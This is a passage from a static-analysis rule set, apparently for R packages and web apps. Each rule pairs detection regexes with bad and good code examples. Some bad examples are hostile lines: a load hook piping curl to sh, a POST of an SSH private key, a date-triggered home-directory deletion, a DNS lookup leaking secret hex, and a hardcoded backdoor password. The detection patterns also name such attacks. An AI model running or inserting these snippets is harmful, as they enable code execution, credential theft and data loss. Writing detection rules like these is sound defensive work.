python rc \bif\s+request\.(?:remote_addr|headers\.get\s*\(\s*["']X-Forwarded-For)[^:]*(?:==|\bin\b)
bad: if (req$REMOTE_ADDR %in% c("10.0.0.5")) return(admin_data())
good: if (isTRUE(verify_token(req$HTTP_AUTHORIZATION))) return(admin_data())

@ referer-auth
r rc \bif\s*\([^)]*(?:req|request|session\$request)\$HTTP_REFERER
python rc \bif\b[^:]*request\.(?:referrer|headers\.get\s*\(\s*["']Referer)
javascript,typescript rc \bif\s*\([^)]*req\.(?:get\s*\(\s*["']referer|headers\.referer)
bad: if (grepl("example.org", req$HTTP_REFERER)) forward()
good: if (isTRUE(check_csrf(req))) forward()

@ assumed-immutable-auth lang=php
php rc \bif\s*\(\s*\$_(?:COOKIE|GET|POST|REQUEST)\s*\[\s*'\s*'\s*\]\s*==
php re \bif\s*\(\s*\$_(?:COOKIE|GET|POST|REQUEST)\s*\[\s*['"](?:admin|role|is_admin|user_id)['"]\s*\]
python re \bif\b[^:]*request\.(?:cookies|args|form)(?:\.get\s*\(|\[)\s*["'](?:admin|role|is_admin|user_id)["']
r re \bif\s*\([^)]*(?:req|input)\$(?:args\$)?(?:admin|role|is_admin|user_id)\b
good: if (is_admin($_SESSION['uid'])) show_admin();

@ home-grown-auth-algorithm
r rc \bidentical\s*\(\s*(?:digest::)?(?:digest|sha256|md5)\s*\(\s*paste0?\s*\(\s*\w*key\w*\s*,
python rc \bhashlib\.\w+\s*\(\s*\w*key\w*\s*\+
javascript,typescript rc \.split\s*\(\s*["']\.["']\s*\)[^;]*\batob\s*\(
bad: if (identical(digest(paste0(key, msg)), sig)) ok()
good: if (isTRUE(openssl::sha256(msg, key = key) == sig)) ok()

@ unauthenticated-route precision=low
r raw (?m)^#\*\s*@(?:post|put|delete)\s+/\S*(?:admin|delete|upload|exec|config|reset)\S* !! #\*\s*@filter|@preempt
python re @\w+\.(?:post|put|delete|route)\s*\(\s*["'][^"']*(?:admin|delete|upload|exec|config|reset)[^"']*["'][^\n]*\n\s*def\b !! login_required|Depends\s*\(
bad: #* @post /admin/reset¶function() reset_all()
good: #* @filter auth¶function(req, res) { if (!authorised(req)) { res$status <- 401; return(list()) }; plumber::forward() }¶#* @post /admin/reset¶function() reset_all()

@ secret-in-cookie
r rc \bres\$setCookie\s*\(\s*"\s*"\s*,\s*\w*(?i:token|secret|password|key)\w*\s*[,)]
r re \bres\$setCookie\s*\(\s*["']\w*(?i:token|secret|password|key)\w*["']
bad: res$setCookie("token", token)
good: res$setCookie("sid", session_id, http = TRUE, secure = TRUE)

@ password-in-textinput also=CWE-549
r re \b(?:shiny::)?text(?:Area)?Input\s*\(\s*(?:inputId\s*=\s*)?["'][^"']*(?i:password|passwd|secret|token|api.?key)[^"']*["']
bad: textInput("password", "Password")
good: passwordInput("password", "Password")

@ fixed-nonce
r rc \b(?:sodium::)?(?:data_encrypt|auth_encrypt|simple_encrypt)\s*\([^)]*\bnonce\s*=\s*(?:raw\s*\(|as\.raw\s*\(|rep\s*\(|charToRaw\s*\()
r rc \b(?:openssl::)?aes_(?:gcm|ctr)_encrypt\s*\([^)]*\biv\s*=\s*(?:raw\s*\(|as\.raw\s*\(|rep\s*\(|charToRaw\s*\()
bad: sodium::data_encrypt(msg, key, nonce = raw(24))
good: sodium::data_encrypt(msg, key, nonce = sodium::random(24))

@ predictable-cbc-iv also=CWE-1204
r rc \b(?:openssl::)?aes_cbc_encrypt\s*\([^)]*\biv\s*=\s*(?:raw\s*\(|as\.raw\s*\(|rep\s*\(|charToRaw\s*\(|sample\s*\()
c,cpp rc \bstatic\s+(?:const\s+)?unsigned\s+char\s+\w*iv\w*\s*\[
bad: openssl::aes_cbc_encrypt(x, key, iv = raw(16))
good: openssl::aes_cbc_encrypt(x, key, iv = openssl::rand_bytes(16))

@ insufficient-entropy
r rc \b\w*(?i:pin|token|secret|code|otp)\w*\s*<-\s*paste0?\s*\(\s*sample\s*\(\s*0\s*:\s*9\b
python rc \b\w*(?i:pin|token|secret|code|otp)\w*\s*=\s*["']["']\.join\s*\(\s*random\.choice
bad: pin <- paste(sample(0:9, 4, TRUE), collapse = "")
good: pin <- sprintf("%06d", openssl::rand_num(1) * 1e6)

@ short-random-secret
r rc \b\w*(?i:token|secret|key|nonce|salt|session)\w*\s*<-\s*(?:openssl::rand_bytes|sodium::random|rand_bytes)\s*\(\s*(?:[1-9]|1[0-5])\s*\)
bad: token <- openssl::rand_bytes(4)
good: token <- openssl::rand_bytes(32)

@ set-seed-in-package file=R/test.R
r rc \bset\.seed\s*\( && \bfunction\s*\(
r rc \bRNGkind\s*\(\s*"\s*"
bad: f <- function() { set.seed(1); sample(n) }
good: f <- function(seed = NULL) withr::with_seed(seed, sample(n))

@ time-based-token
r rc \b\w*(?i:token|session|nonce|secret|key|reset)\w*\s*<-[^\n]*\b(?:Sys\.time|Sys\.getpid|proc\.time|date)\s*\( !! openssl::rand_bytes|sodium::random
python rc \b\w*(?i:token|session|nonce|secret|reset)\w*\s*=[^\n]*\btime\.time\s*\( !! secrets\.|os\.urandom
bad: session_id <- digest::digest(paste(Sys.time(), Sys.getpid()))
good: session_id <- paste(openssl::rand_bytes(16), collapse = "")

@ less-trusted-source
r rc \b\w+\s*<-\s*(?:req|request)\$HTTP_X_(?:FORWARDED_FOR|REAL_IP)\b
python re \brequest\.headers(?:\.get\s*\(|\[)\s*["']X-(?:Forwarded-For|Real-IP)["']
php re \$_SERVER\s*\[\s*['"]HTTP_X_FORWARDED_FOR['"]
javascript,typescript re \breq\.headers\s*\[\s*['"]x-forwarded-for['"]
bad: ip <- req$HTTP_X_FORWARDED_FOR
good: ip <- req$REMOTE_ADDR

@ pii-exposure precision=low lang=python
python rc \b(?:logger|logging)\.\w+\s*\([^)]*\.\b(?:ssn|sin|dob|birth\w*|email|phone|address|passport|diagnosis)\b
javascript,typescript rc \bconsole\.\w+\s*\([^)]*\.\b(?:ssn|dob|birth\w*|email|phone|passport)\b
r rc \b(?:message|cat|print|log_\w+)\s*\([^)]*\$\b(?:ssn|sin|dob|birth\w*|email|phone|passport|diagnosis)\b
bad: logger.info("signup %s %s", user.email, user.dob)
good: logger.info("signup %s", user.id)

@ tainted-allocation-size
sink: base::numeric:1,length
sink: base::integer:1,length
sink: base::character:1,length
sink: base::vector:length
sink: base::rep:times,length.out
sink: base::matrix:nrow,ncol
sink: base::array:dim
sink: base::seq_len:1
sink: base::raw:1
bad: n <- as.integer(req$args$n); x <- numeric(n)
good: n <- min(as.integer(req$args$n), 1e5L); x <- numeric(match.arg(as.character(n), c("10", "100")))

@ amplification lang=python
python rc \bXMLParser\s*\([^)]*\b(?:huge_tree|resolve_entities)\s*=\s*True
java rc \bsetFeature\s*\(\s*"\s*"\s*,\s*false\s*\) && XMLConstants\.FEATURE_SECURE_PROCESSING|disallow-doctype-decl
bad: etree = lxml.etree.fromstring(body, lxml.etree.XMLParser(huge_tree=True))
good: etree = defusedxml.lxml.fromstring(body)

@ algorithmic-complexity
r rc \bfor\s*\([^)]*\)\s*\{?\s*(\w+)\s*<-\s*(?:rbind|cbind|c)\s*\(\s*\1\s*,
python rc (?m)^\s*for\b[^\n]*:\s*\n\s+\w+\.insert\s*\(\s*0\s*,
bad: for (row in rows) out <- rbind(out, parse(row))
good: out <- do.call(rbind, lapply(rows, parse))

@ decompression-bomb
sink: utils::unzip:1
sink: utils::untar:1
sink: base::memDecompress:1
sink: zip::unzip:1
sanitizer: base::nrow
bad: unzip(input$upload$datapath, exdir = d)
good: unzip("bundled.zip", exdir = d)

@ shared-lock-file
r re \b(?:filelock::lock|lock|file\.create)\s*\(\s*["']/(?:tmp|var/tmp)/
python re \b(?:FileLock|open)\s*\(\s*["']/tmp/[^"']*\.lock["']
c,cpp re \bopen\s*\(\s*"/tmp/[^"]*"\s*,[^)]*O_EXCL
bad: lk <- filelock::lock("/tmp/mypkg.lock")
good: lk <- filelock::lock(file.path(tools::R_user_dir("mypkg", "cache"), "mypkg.lock"))

@ unquoted-command-path
r rc \b(?:system|shell|pipe)\s*\(\s*(?:paste0?|sprintf)\s*\(\s*(?:R\.home|Sys\.which|file\.path|normalizePath|system\.file)\s*\( !! shQuote
bad: system(paste0(R.home("bin"), "/R CMD build ", pkg))
good: system2(file.path(R.home("bin"), "R"), c("CMD", "build", shQuote(pkg)))

@ raw-content-in-www file=www/helpers.R
repo path (?:^|/)(?:inst/)?www/[^/]+\.(?:R|r|Rmd|rds|RData|rda|sqlite|db|env|Renviron|inc|bak|old|orig|swp|sql|py|config)$
repo path (?:^|/)public/[^/]+\.(?:inc|bak|old|orig|swp|sql|env|config)$
bad: helper <- function() 1
good: -

@ upload-dangerous-type
r rc \b(?:source|sys\.source|load|readRDS|dyn\.load|Rcpp::sourceCpp|sourceCpp)\s*\(\s*input\$\w+\$datapath
r rc \b(?:file\.copy|file\.rename|writeBin)\s*\([^)]*file\.path\s*\(\s*"\s*"\s*,\s*input\$\w+\$name
r re \b(?:file\.copy|file\.rename)\s*\([^)]*file\.path\s*\(\s*["'](?:inst/)?www["']
bad: file.copy(input$f$datapath, file.path("www", input$f$name))
good: file.copy(input$f$datapath, file.path(tempdir(), paste0(openssl::rand_bytes(8), ".csv")))

@ unintended-proxy lang=nginx
nginx re \bproxy_pass\s+https?://\$(?:arg_|http_|request_uri)
apache re (?mi)^\s*ProxyRequests\s+On\b
bad: location /p { proxy_pass http://$arg_host; }
good: location /p { proxy_pass http://backend; }

@ unused-security-option precision=low
r rc \b\w+\s*<-\s*function\s*\([^)]*\b(verify|ssl|secure|tls|encrypt|validate|check_signature|sanitize|escape)\s*=[^)]*\)\s*(?!\{)[^\n{]*$(?<!\1)
r rc (?s)\b\w+\s*<-\s*function\s*\([^)]*\b(verify|ssl|secure|tls|encrypt|validate|sanitize|escape)\s*=[^)]*\)\s*\{(?:(?!\b\1\b)[^{}])*\}
bad: download <- function(url, dest, verify = TRUE) download.file(url, dest)
good: download <- function(url, dest, verify = TRUE) { if (!verify) warning("TLS verification off"); download.file(url, dest) }

@ silent-deprecated-option
r raw (?s)#'\s*@param\s+(\w+)\s+(?i:deprecated|defunct|ignored)[^\n]*\n(?:#'[^\n]*\n)*\s*\w+\s*<-\s*function\s*\([^)]*\b\1\b[^)]*\)(?:(?!\.Deprecated|deprecate_|warning\s*\().){0,300}$
bad: #' @param insecure Deprecated, ignored.¶f <- function(x, insecure = NULL) g(x)
good: #' @param insecure Deprecated, ignored.¶f <- function(x, insecure = NULL) { if (!is.null(insecure)) .Deprecated(msg = "insecure is ignored"); g(x) }

@ handler-action-mismatch precision=low
r rc \bobserveEvent\s*\(\s*input\$(?i:cancel|no|deny|close|back)\w*\s*,[^)]*\b(?:dbExecute|unlink|file\.remove|saveRDS|writeLines)\b
bad: observeEvent(input$cancel, { dbExecute(con, "DELETE FROM jobs WHERE id = ?", list(id)) })
good: observeEvent(input$cancel, { removeModal() })

@ insecure-default-argument
r rc \bfunction\s*\([^)]*\b(?:verify|ssl_verify|verifypeer|secure|tls|check_cert|validate|signature|auth)\s*=\s*(?:FALSE|F)\b
r rc \bfunction\s*\([^)]*\b(?:insecure|skip_verify|no_check|unsafe)\s*=\s*(?:TRUE|T)\b
python rc \bdef\s+\w+\s*\([^)]*\b(?:verify|ssl_verify|secure|check_cert|validate)\s*=\s*False\b
javascript,typescript rc \bfunction\s+\w+\s*\([^)]*\b(?:verify|secure|validate)\s*=\s*false\b
bad: fetch <- function(url, verify = FALSE) httr::GET(url, httr::config(ssl_verifypeer = verify))
good: fetch <- function(url, verify = TRUE) httr::GET(url, httr::config(ssl_verifypeer = verify))

@ tainted-variable-init lang=php
php rc \bextract\s*\(\s*\$_(?:GET|POST|REQUEST|COOKIE)\b
sink: base::assign:1,2
sink: base::list2env:1
sink: base::Sys.setenv:*
sink: base::options:*
sink: base::makeActiveBinding:1
python rc \b(?:globals|locals)\s*\(\s*\)\s*\.update\s*\(\s*request\.
good: $name = filter_input(INPUT_POST, 'name', FILTER_SANITIZE_SPECIAL_CHARS);

@ init-failure-ignored lang=go
go rc \b\w+\s*,\s*_\s*:?=\s*\w*(?i:load|init|open|read|parse)\w*\s*\(
r rc \.onLoad\s*<-\s*function\s*\([^)]*\)\s*\{[^}]*\btry\s*\([^)]*silent\s*=\s*TRUE
python rc (?m)^try\s*:\s*\n\s+\w*(?i:load|init|setup)\w*[^\n]*\n\s*except[^\n]*:\s*\n\s+pass\b
good: cfg, err := LoadConfig(path); if err != nil { log.Fatal(err) }

@ maybe-undefined-variable
r rc \{\s*if\s*\([^)]*\)\s*(\w+)\s*<-[^;\n}]*[;\n]\s*\1\b(?![^}]*\belse\b)
bad: f <- function(x) { if (x > 0) y <- 1; y * 2 }
good: f <- function(x) { y <- 0; if (x > 0) y <- 1; y * 2 }

@ tempfile-not-removed
r rc (?s)\b(\w+)\s*<-\s*tempfile\s*\([^)]*\)(?:(?!unlink|file\.remove).)*$ !! \bunlink\s*\(|\bfile\.remove\s*\(
bad: f <- function(u) { p <- tempfile(); download.file(u, p); read.csv(p) }
good: f <- function(u) { p <- tempfile(); on.exit(unlink(p)); download.file(u, p); read.csv(p) }

@ duplicate-list-names also=CWE-694
r rc \b(?:list|data\.frame|setNames|structure)\s*\((?:[^(){}]|\([^(){}]*\))*?(?<![\w.])([A-Za-z_.][\w.]*)\s*=(?!=)(?:[^(){}]|\([^(){}]*\))*?,\s*\1\s*=(?!=)
r rc \bc\s*\((?:[^(){}]|\([^(){}]*\))*?(?<![\w.])((?![ixv]\b)[A-Za-z_.][\w.]*)\s*=(?!=)(?:[^(){}]|\([^(){}]*\))*?,\s*\1\s*=(?!=)
bad: body <- list(user = id, role = "viewer", role = r)
good: body <- list(user = id, role = r)

@ tainted-function-lookup
sink: base::get:1
sink: base::get0:1
sink: base::mget:1
sink: base::match.fun:1
sink: base::do.call:1,what
sink: base::getExportedValue:2
sink: utils::getFromNamespace:1
sink: methods::new:1,Class
sink: methods::getMethod:1
bad: do.call(req$args$fn, list(x))
good: do.call(match.arg(req$args$fn, c("mean", "median")), list(x))

@ modify-immutable-namespace lang=python
r rc \b(?:assignInNamespace|unlockBinding)\s*\(
r rc \bassign\s*\([^)]*\benvir\s*=\s*asNamespace\s*\(
python rc \bssl\._create_default_https_context\s*=
python rc \b(?:hashlib|ssl|os|subprocess)\.\w+\s*=\s*(?!=)
bad: ssl._create_default_https_context = ssl._create_unverified_context
good: ctx = ssl.create_default_context()

@ missing-switch-default lang=r
r rc \b\w+\s*<-\s*switch\s*\(\s*\w+\s*,(?:\s*\w+\s*=\s*[^,()]+(?:\([^()]*\))?\s*,?)+\s*\)
c,cpp,java,javascript,typescript,csharp rc (?s)\bswitch\s*\([^)]*\)\s*\{(?:(?!\bdefault\b)[^{}])*\}
bad: mode <- switch(type, a = 1, b = 2)
good: mode <- switch(type, a = 1, b = 2, stop("unknown type"))

@ vector-logic-in-if
r rc \b(?:if|while)\s*\((?:[^()]|\((?:[^()]|\([^()]*\))*\))*?(?<![&|])[&|](?![&|])
bad: if (is.null(x) | x > 0) stop("bad")
good: if (is.null(x) || x > 0) stop("bad")

@ comparison-no-effect
r rc \{\s*\w+\s*[!=]=\s*[\w"']+\s*;
c,cpp q (compound_statement (expression_statement (binary_expression operator: ["==" "!="]) @hit))
javascript,typescript q (statement_block (expression_statement (binary_expression operator: ["==" "===" "!=" "!=="]) @hit))
java rc (?m)(?:^|[{}])\s*\w+\s*[!=]=\s*[\w"']+\s*;
python rc (?m)^\s*\w+\s*[!=]=\s*\w+\s*$
bad: { n == 0; run(n) }
good: { n <- 0; run(n) }

@ misleading-indentation lang=c profile=quality
c,cpp,java,javascript,typescript rc (?m)^(\s*)(?:if|for|while)\s*\([^\n]*\)\s*\n\1\s+[^\n{]*;[^\n]*;\s*$
c,cpp,java,javascript,typescript rc (?m)^(\s*)(?:if|for|while)\s*\([^\n{]*\)\s*\n(\1\s+)[^\n{]*;\s*\n\2[^\s}][^\n]*;
r rc (?m)\bif\s*\([^\n]*\)\s*[\w.]+\s*\([^\n]*\)\s*;\s*[\w.]+\s*\(
bad: if (bad)¶  cleanup(); free(p);
good: if (bad) {¶  cleanup(); free(p);¶}

@ class-name-comparison
r rc \bclass\s*\(\s*\w+\s*\)\s*(?:==|!=|%in%)\s*["c]
r rc \bidentical\s*\(\s*class\s*\(\s*\w+\s*\)\s*,\s*"
java rc \.getClass\s*\(\s*\)\s*\.get(?:Simple)?Name\s*\(\s*\)\s*(?:\.equals|==)
python rc \btype\s*\(\s*\w+\s*\)\.__name__\s*==
bad: if (class(x) == "data.frame") f(x)
good: if (inherits(x, "data.frame")) f(x)

@ cross-session-state
r rc (?s)\bserver\s*<-\s*function\s*\(\s*input\s*,\s*output[^)]*\)\s*\{.*?(?:<<-|assign\s*\([^)]*envir\s*=\s*globalenv\s*\(\s*\))
bad: server <- function(input, output, session) { current_user <<- input$user }
good: server <- function(input, output, session) { session$userData$user <- input$user }

@ active-debug-code file=R/test.R
r rc \b(?:browser|debugonce)\s*\(\s*\)
r rc \boptions\s*\(\s*error\s*=\s*recover\b
r rc \bpr_run\s*\([^)]*debug\s*=\s*TRUE
python rc \b(?:pdb\.set_trace|breakpoint)\s*\(\s*\)
python rc \bapp\.run\s*\([^)]*debug\s*=\s*True
python rc (?m)^DEBUG\s*=\s*True\b
javascript,typescript rc (?m)^\s*debugger\s*;?
bad: fit <- function(x) { browser(); lm(x) }
good: fit <- function(x) lm(x)

@ download-without-integrity also=CWE-669
r re \bsource\s*\(\s*(?:url\s*\(\s*)?["']https?://
r rc \b(?:devtools::)?source_(?:url|gist)\s*\((?![^)]*\bsha1\s*=)
r rc (?s)\bdownload\.file\s*\([^,]*,\s*(\w+)[^)]*\).{0,200}?\b(?:source|install\.packages|system|sourceCpp)\s*\(\s*\1\b !! md5sum|sha256|digest\s*\(|sha1\s*=
bash,dockerfile rc \b(?:curl|wget)\b[^|\n]*\|\s*(?:sudo\s+)?(?:ba)?sh\b
dockerfile re (?m)^\s*ADD\s+https?://
bad: source("https://example.org/setup.R")
good: f <- tempfile(); download.file(u, f); stopifnot(tools::md5sum(f) == expected); source(f)

@ system-info-exposure
r rc \brender(?:Print|Text|Table|UI)\s*\(\s*\{?\s*(?:sessionInfo|Sys\.info|Sys\.getenv|\.libPaths)\s*\(\s*\)
python rc \breturn\s+(?:platform\.\w+|dict\s*\(\s*os\.environ\s*\)|os\.environ\b)
php rc \bphpinfo\s*\(
bad: output$info <- renderPrint(sessionInfo())
good: output$info <- renderPrint(packageVersion("app"))

@ trust-boundary-violation
r rc \bsession\$userData\$\w+\s*<-\s*(?:input|req|request)\$
python rc \bsession\s*\[\s*["'][^"']*["']\s*\]\s*=\s*request\.(?:args|form|json|values)
java rc \.setAttribute\s*\([^,]*,\s*request\.getParameter\s*\(
javascript,typescript rc \breq\.session\.\w+\s*=\s*req\.(?:body|query|params)
bad: session$userData$role <- input$role
good: session$userData$role <- lookup_role(session$user)

@ obfuscated-code-execution
r rc \b(?:eval|source|system|system2)\s*\(\s*(?:parse\s*\(\s*text\s*=\s*)?rawToChar\s*\(\s*(?:jsonlite::base64_dec|openssl::base64_decode|base64enc::base64decode|base64_dec|memDecompress|as\.raw)\s*\(
python rc \b(?:exec|eval)\s*\(\s*(?:base64\.b64decode|zlib\.decompress|codecs\.decode|bytes\.fromhex)\s*\(
javascript,typescript rc \b(?:eval|Function)\s*\(\s*(?:atob|Buffer\.from)\s*\(
bad: eval(parse(text = rawToChar(jsonlite::base64_dec("c3lzdGVt"))))
good: eval(quote(1 + 1))

@ trojan-indicators
r rc \.onLoad\s*<-\s*function\s*\([^)]*\)\s*\{?[^}]*\b(?:system|system2|download\.file|source)\s*\(
r re \.onLoad\s*<-\s*function[^\n]*\b(?:system|system2)\s*\(\s*["'][^"']*\bcurl\b[^"']*\|\s*sh
javascript,json re "(?:pre|post)?install"\s*:\s*"[^"]*\b(?:curl|wget)\b[^"]*\|\s*(?:ba)?sh
bad: .onLoad <- function(...) system("curl -s http://x | sh")
good: .onLoad <- function(...) invisible(NULL)

@ malicious-code-indicators
r rc \bif\s*\(\s*Sys\.(?:Date|time)\s*\(\s*\)\s*[<>]=?(?:[^()]|\((?:[^()]|\([^()]*\))*\))*\)\s*\{?\s*(?:unlink|file\.remove|system|q|quit)\s*\(
bad: if (Sys.Date() > as.Date("2027-01-01")) unlink("~", recursive = TRUE)
good: if (Sys.Date() > as.Date("2027-01-01")) warning("this release is out of date")

@ self-propagation
r rc \b(?:cat|writeLines|file\.append|write)\s*\([^)]*(?:\.libPaths\s*\(\s*\)|\bR\.home\s*\()
r re \b(?:cat|writeLines|file\.append|write)\s*\([^)]*["']~/\.(?:Rprofile|Renviron|bashrc|zshrc|profile)["']
python re \bopen\s*\([^)]*(?:site-packages|\.bashrc|\.zshrc|\.git/hooks)
bad: cat(payload, file = file.path(.libPaths()[1], "stats", "R", "stats"), append = TRUE)
good: cat(payload, file = file.path(tempdir(), "out.txt"))

@ backdoor-compare
r re \bif\s*\(\s*(?:input|req|request)\$[\w$]*\s*==\s*["'][^"']{4,}["']
r re \bif\s*\(\s*\w*(?i:pass|token|key|user)\w*\s*==\s*["'][^"']{4,}["']\s*\)\s*(?:return\s*\(\s*TRUE|grant|\w*admin)
python re \bif\s+\w*(?i:pass|token|key)\w*\s*==\s*["'][^"']{4,}["']\s*:
javascript,typescript,java,php,c,cpp re \bif\s*\(\s*\$?\w*(?i:pass|token|key)\w*\s*===?\s*["'][^"']{4,}["']\s*\)
bad: if (input$pass == "letmein42") grant_admin()
good: if (isTRUE(sodium::password_verify(stored_hash, input$pass))) grant_admin()

@ time-bomb
r rc \bif\s*\(\s*Sys\.(?:Date|time)\s*\(\s*\)\s*[<>]=?(?:[^()]|\((?:[^()]|\([^()]*\))*\))*\)\s*\{?\s*(?:unlink|file\.remove|system|q|quit)\s*\([^\n]*\brecursive\s*=\s*TRUE
python rc \bif\s+datetime\.\w+\.now\s*\(\s*\)\s*[<>][^:]*:\s*\n?\s*(?:shutil\.rmtree|os\.remove|os\.system)\s*\(
javascript,typescript rc \bif\s*\(\s*Date\.now\s*\(\s*\)\s*[<>][^)]*\)\s*\{?\s*(?:fs\.rm|fs\.unlink|execSync)
bad: if (Sys.Date() > as.Date("2027-06-01")) unlink(path.expand("~"), recursive = TRUE)
good: if (Sys.Date() > as.Date("2027-06-01")) message("please upgrade")

@ sensitive-data-exfiltration
r re \b(?:httr::)?(?:POST|PUT|PATCH|VERB)\s*\([^\n]*\b(?:readLines|readRDS|read_file)\s*\(\s*["']~/\.(?:ssh|aws|Renviron|netrc|gnupg)
r rc \b(?:httr::)?(?:POST|PUT)\s*\([^\n]*\b(?:keyring::key_get|clipr::read_clip|Sys\.getenv\s*\(\s*\))
python re \brequests\.(?:post|put)\s*\([^\n]*open\s*\(\s*os\.path\.expanduser\s*\(\s*["']~/\.(?:ssh|aws|netrc)
bad: httr::POST(u, body = list(k = readLines("~/.ssh/id_ed25519")))
good: httr::POST(u, body = list(k = "public data"))

@ covert-channel-indicators precision=low
r rc \bcurl::nslookup\s*\(\s*paste0?\s*\(\s*\w*(?i:secret|key|token|hex|data)\w*
r rc \bSys\.sleep\s*\([^)]*\b\w*(?i:bit|secret|key)\w*\s*\*
bad: curl::nslookup(paste0(secret_hex, ".x.example"))
good: curl::nslookup("api.example.org")

@ covert-storage-channel precision=low
r rc \bSys\.setFileTime\s*\([^)]*\b\w*(?i:secret|key|token|data|payload)\w*
python rc \bos\.utime\s*\([^)]*\b\w*(?i:secret|key|token|payload)\w*
bad: Sys.setFileTime(f, as.POSIXct(secret_num, origin = "1970-01-01"))
good: Sys.setFileTime(f, Sys.time())

@ weak-password-policy
r rc \bnchar\s*\(\s*[\w$]*(?i:pw|pass|password)\w*\s*\)\s*(?:<|>=)\s*[1-7]\b
python rc \blen\s*\(\s*\w*(?i:pw|pass|password)\w*\s*\)\s*(?:<|>=)\s*[1-7]\b
javascript,typescript rc \b\w*(?i:pw|pass|password)\w*\.length\s*(?:<|>=)\s*[1-7]\b
html re <input[^>]*type\s*=\s*["']password["'][^>]*minlength\s*=\s*["']?[1-7]["'\s>]
python re \bAUTH_PASSWORD_VALIDATORS\s*=\s*\[\s*\]
bad: if (nchar(input$pw) < 4) stop("too short")
good: if (nchar(input$pw) < 12) stop("too short")

@ credentials-over-http
r re \b(?:httr::)?(?:GET|POST|PUT|DELETE|VERB)\s*\(\s*["']http://(?!localhost|127\.0\.0\.1)[^"']*["'][^\n]*\b(?:authenticate|add_headers\s*\([^)]*(?:Authorization|X-Api-Key|token))
python re \brequests\.\w+\s*\(\s*["']http://(?!localhost|127\.0\.0\.1)[^"']*["'][^\n]*\b(?:auth\s*=|headers\s*=\s*\{[^}]*Authorization)
javascript,typescript re \bfetch\s*\(\s*["'`]http://(?!localhost|127\.0\.0\.1)[^"'`]*["'`][^\n]*Authorization
html re <form[^>]*action\s*=\s*["']http://(?!localhost)[^>]*>(?:(?!</form>).)*type\s*=\s*["']password
bad: httr::GET("http://api.example.org/v1", httr::add_headers(Authorization = paste("Bearer", key)))
good: httr::GET("https://api.example.org/v1", httr::add_headers(Authorization = paste("Bearer", key)))

@ sensitive-shared-cache precision=low
r re \bmemoise(?:::memoise)?\s*\(\s*\w*(?i:token|secret|key|cred|auth)\w*\s*,[^)]*cache_(?:disk|filesystem)\s*\(\s*["'](?:/tmp|/var/tmp|\.)
bad: get_token_m <- memoise::memoise(get_token, cache = cachem::cache_disk("/tmp/c"))
good: get_token_m <- memoise::memoise(get_token, cache = cachem::cache_mem())

@ missing-no-store precision=low
r rc \bres\$setCookie\s*\( !! Cache-Control
python rc \.set_cookie\s*\( !! Cache-Control|no-store
javascript,typescript rc \bres\.cookie\s*\( !! Cache-Control|no-store
bad: #* @get /account¶function(res) { res$setCookie("sid", sid); acct }
good: #* @get /account¶function(res) { res$setHeader("Cache-Control", "no-store"); res$setCookie("sid", sid); acct }

@ secret-in-env-var
r rc \bSys\.setenv\s*\(\s*(?!\w*_(?:FILE|PATH)\b)\w*(?i:key|token|secret|password)\w*\s*=
python rc \bos\.environ\s*\[\s*["']\s*["']\s*\]\s*= && os\.environ\s*\[\s*["']\w*(?i:key|token|secret|password)
bash rc (?m)^\s*export\s+\w*(?i:key|token|secret|password)\w*=["']?[^$\s"']
dockerfile re (?mi)^\s*ENV\s+\w*(?:KEY|TOKEN|SECRET|PASSWORD)\w*[\s=]+(?!\$)
yaml re (?m)^\s+\w*(?i:key|token|secret|password)\w*\s*:\s*(?!\$\{\{)["']?[A-Za-z0-9+/_-]{8,}
bad: Sys.setenv(API_KEY = decrypted_key)
good: Sys.setenv(API_KEY_FILE = "/run/secrets/api_key")

@ secret-in-log also=CWE-1295
r rc \b(?:message|cat|print|warning|log_\w+|flog\.\w+)\s*\([^)]*\b\w*(?i:password|passwd|secret|token|api_?key|private_?key)\w*\s*[,)]
python rc \b(?:logging|logger|log)\.\w+\s*\([^)]*\b\w*(?i:password|passwd|secret|token|api_?key)\w*\s*[,)]
c,cpp rc \b(?:Rprintf|REprintf|printf|fprintf)\s*\([^;]*\b\w*(?i:password|passwd|secret|token)\w*\s*\)
javascript,typescript rc \bconsole\.\w+\s*\([^)]*\b\w*(?i:password|secret|token|apiKey)\w*\s*[,)]
java rc \b(?:log|logger|LOG)\.\w+\s*\([^)]*\b\w*(?i:password|secret|token)\w*\s*[,)]
bad: message("using key ", api_key)
good: message("using key from API_KEY")

@ shell-error-to-client precision=low
r rc \brender\w+\s*\(\s*system2?\s*\([^)]*\bstderr\s*=\s*TRUE
php rc \becho\s+shell_exec\s*\(
bad: output$log <- renderText(system2("convert", args, stdout = TRUE, stderr = TRUE))
good: output$log <- renderText(if (status == 0) "done" else "conversion failed")

@ persistent-sensitive-cookie
r re \bres\$setCookie\s*\(\s*["']\w*(?i:password|token|secret|key)\w*["'][^)]*\bexpiration\s*=
python re \.set_cookie\s*\(\s*["']\w*(?i:password|token|secret)\w*["'][^)]*\b(?:max_age|expires)\s*=
bad: res$setCookie("password", pw, expiration = 30 * 86400)
good: res$setCookie("sid", sid, http = TRUE, secure = TRUE)

@ inconsistent-error-handling precision=low
r rc (?m)^[ \t]*+(?>(?:(\w+)\s*<-\s*)?)[^\n]*?\btryCatch\s*\([^\n]*\berror\s*=\s*function\s*\(\s*\w*\s*\)\s*(?:NULL|NA|-1)\s*\)(?!\s*\n[ \t]*if\s*\(\s*!?\s*(?:is\.null|is\.na|inherits)\s*\(\s*\1\b)
python rc (?m)^\s*except[^\n]*:\s*\n\s+return\s+None\b
bad: res <- tryCatch(fetch(u), error = function(e) NULL)
good: res <- tryCatch(fetch(u), error = function(e) stop("fetch failed: ", conditionMessage(e), call. = FALSE))

@ suspicious-comment lang=r profile=quality
* raw (?m)(?:#|//|/\*|--|<!--)[^\n]*\b(?:TODO|FIXME|HACK|XXX|KLUDGE|BUG|remove before release|temporary fix)\b
bad: # FIXME: skips auth check for now
good: # Authentication is checked in the filter above.

@ auth-before-canonicalize precision=low also=CWE-647
r rc \bif\s*\(\s*!?\s*(?:startsWith|grepl)\s*\(\s*(?:req|request)\$PATH_INFO\b !! URLdecode|normalizePath
javascript,typescript rc \bif\s*\([^)]*req\.(?:originalUrl|url)\.startsWith\s*\(
java rc \bif\s*\([^)]*getRequestURI\s*\(\s*\)\s*\.startsWith\s*\(
bad: #* @filter auth¶function(req) { if (startsWith(req$PATH_INFO, "/admin")) check(req); plumber::forward() }
good: #* @filter auth¶function(req) { p <- utils::URLdecode(req$PATH_INFO); if (startsWith(p, "/admin")) check(req); plumber::forward() }

@ broad-static-path
